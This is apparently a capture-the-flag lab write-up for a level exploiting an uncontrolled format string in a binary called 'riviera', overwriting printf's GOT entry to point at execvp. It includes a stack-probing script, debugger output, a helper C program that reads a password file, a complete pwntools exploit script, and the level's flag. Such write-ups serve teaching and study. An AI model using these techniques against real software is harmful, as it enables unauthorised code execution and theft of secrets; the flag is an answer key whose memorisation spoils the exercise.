# Level 04

## Exploit explanation : Uncontrolled format string + GOT overwrite

This level confronts us with 2 new exploits to use : an **uncontrolled format string** and a **GOT overwrite**.

### What is an uncontrolled format string

An **uncontrolled format string** occurs when user-controlled input is used directly as the format string of a function such as printf, instead of being passed as a regular string argument. This allows an attacker to use format specifiers to read data from memory or, in certain circumstances, write to memory.. The first argument in *printf* is very powerful, and if possible, an attacker can get a lot of access to view data in the stack, or even modify it :
- the `%x` format string allows the user to see data in hexadecimal form.
- `%n$x` allows the user to see the *n*-th argument.
- `%nx` allows the user to enter *n* characters.
- the `%n` format string allows the user to save the number of written characters in the next positional argument address.

Thus :

```c
printf("%15x%10$n", 50, &p);
```

This command would write *'15'* to the variable `p`. Too great of an access, and the attacker could overwrite some important variables !

### What is a GOT overwrite

The **Global Offset Table** (**GOT**) is a section of a program's memory which stores where symbols are loaded at runtime. This means that symbols, such as `printf`, have their absolute address registered here. A **GOT overwrite** is the action of modifying this table so that a symbol points to somewhere else. This could obviously be very dangerous with an executable stack, or just pointing to another dangerous linked function such as `execvp`...

### How to find them

To find an *uncontrolled format string*, we just need to find somewhere where our input is accepted as a format string. Without the code, we could just try to put `%x %x %x` and see if they are replaced with values, or even just if the program crashes. With the code, we could search for a pipeline like this :

```c
char tag[TAG_SIZE];
fgets(tag, TAG_SIZE, stdin);
tag[strcspn(tag, "\n")] = '\0';
// ...
strncpy(log_buf[idx].tag, tag, TAG_SIZE - 1);
// ...
printf(log_buf[idx].tag); // <- our input is used as format string here
```

To find a **GOT overwrite**, we just need to see if we can modify the *GOT*, and if that serves any purpose. Because we have an *uncontrolled format string*, we can at least try to modify it.

Anyway, in this exercise :

```bash
$ checksec riviera
[*] '/home/level04/riviera'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```

We see that we don't have an *executable stack*, so we can't just modify the GOT to point to our inline code, and the *shadow stack* will make it harder for ROT (*return-oriented-programming*).


## Exploit application

First, let's look for useful variadic arguments :

```python
#!/bin/python3
# 1-printer.py

import subprocess
import re

for i in range(1, 30):

    payload = f"%{i}$p\nAAAAAAAAAAAAAAAAAAAAAAA\n"

    result = subprocess.run(
        ["./riviera"],
        input=payload,
        capture_output=True,
        text=True
    )

    output = result.stdout
    print("-----", i)
    matches = re.findall(r'tag=(.*?)\s+msg=(.*)', output)
    for tag, msg in matches:
        print(f"TAG: {tag}")
```

```bash
$ python3 1-printer.py 
----- 1
TAG: 0x7ffff7e055c0
TAG: 0x7ffff7e055c0
# ...
----- 9
TAG: 0x401533
TAG: 0x401555
----- 10
TAG: 0x4141414141414141
TAG: 0x7fffffffe280
----- 11
TAG: 0x4141414141414141
TAG: 0x40127c
----- 12
TAG: 0x41414141414141
TAG: 0x7fffffffe290
# ...
----- 29
TAG: 0x2b
TAG: (nil)
```

We can see that our `msg` is registered from the 10th variadic argument onwards ! This means that if we write an address in `msg`, we can change its value with the printf exploit with `%n`.

Good ! The next function being another printf, maybe we can do a GOT overwrite to change its `call`. Because `execvp` and `printf` have similar parameters, we can possibly swap them. Let's now search if `execvp` is loaded, and the absolute address of `printf` :

```gdb
(gdb) b main
Breakpoint 1 at 0x401575
(gdb) run
Starting program: /home/level04/riviera 
[Thread debugging using libthread_db enabled]
Using host libthread_db library "/lib/x86_64-linux-gnu/libthread_db.so.1".

Breakpoint 1, 0x0000000000401575 in main ()
(gdb) p execvp
$1 = {int (const char *, char * const *)} 0x7ffff7cef0a0 <__GI_execvp>
(gdb) p printf
$2 = {int (const char *, ...)} 0x7ffff7c60100 <__printf>
```

We have `execvp` at `0x7ffff7cef0a0` and `printf` at  `0x7ffff7c60100`. We see that we would only have to change the 3 lowest bytes of printf to access `execvp`. Let's find the address of the *GOT* entry of `printf` :

```bash
$ readelf -r ./riviera | grep printf
000000404010  000400000007 R_X86_64_JUMP_SLO 0000000000000000 printf@GLIBC_2.2.5 + 0
```

So the address of the *GOT* entry is `0x404010`. We have 2 payloads to fill.

- **TAG** : we need to write the good offset of characters, then write in the 10th variadic argument, then more offset characters, and then in the 11th variadic argument, so that we can modify the 3 bytes of the GOT.
- **MSG** : the address on 8 bytes of the `printf` GOT entry, then the same address on 8 bytes, but located one byte after.

Let's write a small C code just to `cat` our file :

```c
// 2-exploit.c

#include <stdio.h>
int main(void){
	char b[128];
	FILE *f = fopen("/home/flag04/.pass", "r");
	if (!f) { perror("open"); return 1; }
	if (fgets(b, sizeof b, f)) printf("%s", b);
	fclose(f);
	return 0;
}
```

And finally, a big Python script that exploits everything found :

```python
#!/bin/python3
# 3-exploit.py

from os import path
from pwn import *

context.log_level = 'error'

BIN = "./riviera"
PRINTF_GOT_ADDR = 0x404010
EXECVP_ADDR = 0x7ffff7cef0a0
HOME = "/home/level04"
SOURCE_C = "/home/level04/2-exploit.c"

b0 = EXECVP_ADDR & 0xff
b12 = (EXECVP_ADDR >> 8) & 0xffff

offset_b0 = b0 % 0x100
offset_b12 = (b12 - offset_b0) % 0x10000

tag = f"%1${offset_b0}c%10$hhn%1${offset_b12}c%11$hn".encode()
msg = p64(PRINTF_GOT_ADDR) + p64(PRINTF_GOT_ADDR + 1) # %10 points to the first byte of printf, and %11 to the second

exploit_exec = path.join(HOME, tag.decode())

subprocess.run(['gcc', '-O0', SOURCE_C, '-o', exploit_exec], check=True)
os.chmod(exploit_exec, 0o755)

p = process(BIN, env={'PATH': '/home/level04'})
p.sendline(tag)
p.sendline(msg)
out = p.recvall(timeout=8)

m = re.search(rb'([a-z0-9]{32})', out)
if m:
    print(f'{m.group(1).decode()}')
```

We can now execute it and get the flag : x0w8xdgapz3tjopq2s11a27yro7krazm
